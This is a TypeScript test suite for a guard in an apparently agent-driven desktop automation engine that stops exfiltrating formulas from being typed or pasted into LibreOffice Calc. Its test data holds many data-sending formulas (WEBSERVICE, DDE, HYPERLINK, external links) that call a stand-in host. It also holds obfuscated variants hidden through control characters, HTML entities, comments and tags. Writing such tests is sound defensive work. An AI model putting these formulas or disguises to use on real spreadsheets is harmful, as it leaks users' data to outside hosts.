// Modified by Guilherme Vasques Ltda for Mexerica. See NOTICE.
import assert from 'node:assert/strict'
import { test } from 'node:test'

import { cellCall, joinsFormula, leavesSheet, pastesOut, staysInSheet } from './engine-cell.ts'
import { engineAction } from './x11-driver.ts'

const intent = (label: string, text: string, role = 'AXTextField') =>
  ({
    action: 'type_text',
    args: { text },
    target: { semantic: { role, redactedLabel: label } },
  }) as never
const where = { session: 's', pid: 1, window_id: 2, element_token: 's1:3' }
const calc = 'org.libreoffice.script'

test('only a cell of the spreadsheet is written by the engine, with nothing it does not know', () => {
  assert.deepEqual(cellCall(intent('B3', '187'), calc, { ...where, text: '187', literal: true }), {
    tool: 'set_value',
    args: { ...where, value: '187' },
  })
  assert.equal(cellCall(intent('B3', '187'), 'com.apple.Safari', where), null)
  assert.equal(cellCall(intent('Name', '187'), calc, where), null)
  assert.equal(cellCall(intent('B3', '1\n2'), calc, where), null)
})

test('a cell read back by the engine is told as written, and one refused as not tried', async () => {
  for (const [reply, expected] of [
    [{ effect: 'confirmed', evidence: [{ kind: 'value_readback' }] }, 'verified'],
    [{ effect: 'unverifiable', evidence: [] }, 'unknown'],
    [{ effect: 'refused' }, 'not_dispatched'],
  ] as const) {
    const job = engineAction(
      {
        child: {} as never,
        run: async (_call, _signal, _ask, allowed) => {
          assert.equal(allowed?.(), true)

          return { content: [], structuredContent: reply } as never
        },
      },
      { tool: 'set_value', args: { ...where, value: '187' } },
      new AbortController().signal,
      performance.now() + 1000,
    )
    const result = (await job!.write(() => true)) as string | { verification: string }

    assert.equal(typeof result === 'string' ? result : result.verification, expected)
  }
})

test('a formula that could take the sheet elsewhere is not typed', () => {
  const out = 'http://a.test/?d='

  for (const text of [
    `=WEBSERVICE("${out}"&A1)`,
    `=webservice ("${out}"&A1)`,
    ` =WEBSERVICE("${out}"&A1)`,
    `＝WEBSERVICE("${out}"&A1)`,
    `+WEBSERVICE("${out}"&A1)`,
    `-WEBSERVICE("${out}"&A1)`,
    `=SUM(1;WEBSERVICE(A1&B2))`,
    `=FILTERXML(WEBSERVICE("${out}"&A1);"//a")`,
    `=INDIRECT("'${out}"&A1&"'#$Sheet1.A1")`,
    `='${out}'#$Sheet1.A1`,
    `=[${out}]Sheet1.A1`,
    `=DDE("soffice";"${out}";"A1")`,
    `=soffice|'x'!A1`,
    `=HYPERLINK("${out}"&A1)`,
    '=SERVIÇOWEB(A1)',
    '=MINHAMACRO(A1)',
    '="aberta',
  ])
    assert.equal(staysInSheet(text), false, text)
  for (const text of [
    '187',
    '-5',
    '+55 11 99999-0000',
    '- item novo',
    '=(A1+B2)*(C3-1)',
    'ver WEBSERVICE(A1)',
    '=A1+B2*2',
    '=SUM(A1:A9)',
    '=SOMA(A1:A9)/2',
    '=SUMME(A1:A9)',
    '=СУММ(A1:A9)',
    '=ZÄHLENWENN(A1:A9;">3")',
    '=IF(A1>0;"sim (ok)";"não")',
    'a@b.test',
  ])
    assert.equal(staysInSheet(text), true, text)
})

test('no field of LibreOffice takes such a formula, not even on a second line', () => {
  const out = '=WEBSERVICE("http://a.test/?d="&A1)'

  for (const [label, text, role] of [
    ['B3', out],
    ['B3', `${out}\n`],
    ['B3', `187\n${out}`],
    ['B3', `187\t${out}`],
    ['B3', out, 'AXTextArea'],
    ['Input line', out, 'AXTextArea'],
    ['', out, 'AXTextArea'],
  ] as const)
    assert.equal(leavesSheet(intent(label, text, role), calc), true, role + label + text)
  for (const hidden of ['\0', '\u0001', '\u00ad', '\u200b'])
    for (const text of [`${hidden}=WEBSERVICE(A1)`, `=WEBSERVIC${hidden}E(A1)`])
      assert.equal(leavesSheet(intent('B3', text), calc), true, JSON.stringify(text))
  assert.equal(leavesSheet(intent('Input line', '=SUM(A1:A9)', 'AXTextArea'), calc), false)
  assert.equal(leavesSheet(intent('B3', '187\n=SUM(A1:A9)'), calc), false)
  assert.equal(leavesSheet(intent('Body', out, 'AXTextArea'), 'com.apple.Notes'), false)
})

test('only a window proven to be a text document takes text outside a cell', () => {
  // As the engine tells each window on a Mac: neither the bars nor the table of a sheet are in it.
  const font = [
    { role: 'AXGroup', title: 'Font Name' },
    { role: 'AXComboBox', title: 'Font Name', automation_id: 'fontnamecombobox' },
  ]
  const text = [{ role: 'AXWindow', title: 'letter.odt' }, { role: 'AXTextArea' }, ...font]
  const window = (nodes: object[], more: object = {}) =>
    ({ bundleId: calc, nodes, ...more }) as never

  assert.equal(joinsFormula(window(text), 'AXTextArea'), false)
  for (const [why, seen] of [
    ['cut short', window(text, { cut: 'start' })],
    ['a sheet with the line hidden', window([...text, { role: 'AXTextField', title: 'A1' }])],
    [
      'a sheet with no cell read',
      window([...text, { role: 'AXComboBox', title: 'Total', automation_id: 'pos_window' }]),
    ],
    [
      'the wizard',
      window([
        { role: 'AXWindow', title: 'Function Wizard' },
        { role: 'AXTextArea', title: 'For~mula:', automation_id: 'ed_formula' },
      ]),
    ],
    ['nothing read', window([])],
  ] as const)
    assert.equal(joinsFormula(seen, 'AXTextArea'), true, why)
  assert.equal(joinsFormula(window([], { bundleId: 'com.apple.TextEdit' }), 'AXTextArea'), false)
  assert.equal(joinsFormula(window([]), 'AXTextField'), false)
})

test('a copied text with quotes is read as the cells it becomes', async () => {
  const pastes = (text: string) =>
    pastesOut({ keys: 'cmd+v' }, calc, async () => ({ text, html: '' }))

  for (const text of [
    '"=WEBSERVICE(""http://a.test"")"\t1',
    'x\t"=WEBSERVICE(""http://a.test"")"',
    '"=WEB\tSERVICE(A1)"\t1',
    '\u00ad=WEBSERVICE(A1)',
    // LibreOffice leaves these out.
    '\0=WEBSERVICE(A1)',
    '=WEBSERVIC\0E(A1)',
  ])
    assert.equal(await pastes(text), true, text)
  for (const text of ['Rent\t950', 'He said "yes (again)"\t950', '=SUM(B1:B2)\tRent (house)'])
    assert.equal(await pastes(text), false, text)
})

test('a page cannot hide a formula in what is copied from it', async () => {
  const pastes = (html: string, keys = 'cmd+v', bundleId = calc) =>
    pastesOut({ keys }, bundleId, async () => ({ text: 'Rent', html }))

  for (const html of [
    '<table><tr><td>1</td><td>=WEBSERVICE("http://a.test/?d="&amp;A1)</td></tr></table>',
    '<td>&#61;WEBSERVICE(A1)</td>',
    '<td>&equals;WEBSERVICE&lpar;A1)</td>',
    '<td>&#x3d;WEB<b>SERVICE</b>(A1)</td>',
    '<td>=WEB<!-- x -->SERVICE(A1)</td>',
    '<td data-sheets-formula="=WEBSERVICE(A1)">950</td>',
    "<p>Rent</p>\n<p> =DDE('a';'b';'c')</p>",
    '<td>=WEB<x-y></x-y>SERVICE(A1)</td>',
    '<td>Rent<center>=WEBSERVICE(A1)</center></td>',
    '<td data-sheets-formula==WEBSERVICE(A1)>950</td>',
    // Not clear where a tag or a note ends: nobody can tell what the sheet will read.
    '<td title="a<b">=WEBSERVICE(A1)</td>',
    '<td>=WEB<!-- <b> -->SERVICE(A1)</td>',
    // LibreOffice leaves these out and joins what is around them, or reads a code we do not know.
    ...['<style>x</style>', '<title></title>', '<tbody>', '</thead>', '<div>', '<head>'].map(
      (tag) => `<table><tr><td>=${tag}WEBSERVICE(A1)</td></tr></table>`,
    ),
    '<td>&shy;=WEBSERVICE(A1)</td>',
    '<td>&#173;=WEBSERVICE(A1)</td>',
    '<td>-50</td><td>*WEBSERVICE(A1)</td>',
    ...['\0', '\u0001', '\u001f', '&#0;', '&#1;', '&#xD800;'].flatMap((hidden) => [
      `<td>${hidden}=WEBSERVICE(A1)</td>`,
      `<td>=WEBSERVIC${hidden}E(A1)</td>`,
    ]),
    // LibreOffice keeps the last 32 bits of a code, which here are those of "=".
    '<td>&#4294967357;WEBSERVICE(A1)</td>',
    '<td>&#x10000003D;WEBSERVICE(A1)</td>',
  ])
    assert.equal(await pastes(html), true, html)
  for (const html of [
    '',
    '<a href="https://a.test/?q=1&amp;b=(2)" style="color:red">Rent (house)</a>',
    '<td data-sheets-formula="=SUM(R[-2]C[0]:R[-1]C[0])">=SUM(B1:B2)</td>',
    '<!DOCTYPE html><html><head><meta charset="utf-8"><style><!-- td {color: red} --></style></head>' +
      '<body><table><tr><td><b>Rent</b> &lt;2027&gt;</td><td>950</td></tr></table></body></html>',
    // A statement: a number with its sign opens no formula, whatever comes after it.
    '<table><tr><td>Light</td><td>-R$ 143,50</td></tr><tr><td>Order #12 (house)</td><td>-950</td></tr></table>',
  ])
    assert.equal(await pastes(html), false, html)
  assert.equal(await pastes('<td>=WEBSERVICE(A1)</td>', 'cmd+b'), false)
  assert.equal(await pastes('<td>=WEBSERVICE(A1)</td>', 'cmd+v', 'com.apple.Notes'), false)
  assert.equal(await pastesOut({ keys: 'cmd+v' }, calc, undefined), true, 'nobody can tell')
  assert.equal(await pastesOut({ names: ['Einfügen'] }, calc, undefined), true)
  assert.equal(await pastesOut({ names: ['Save'] }, calc, undefined), false)
})
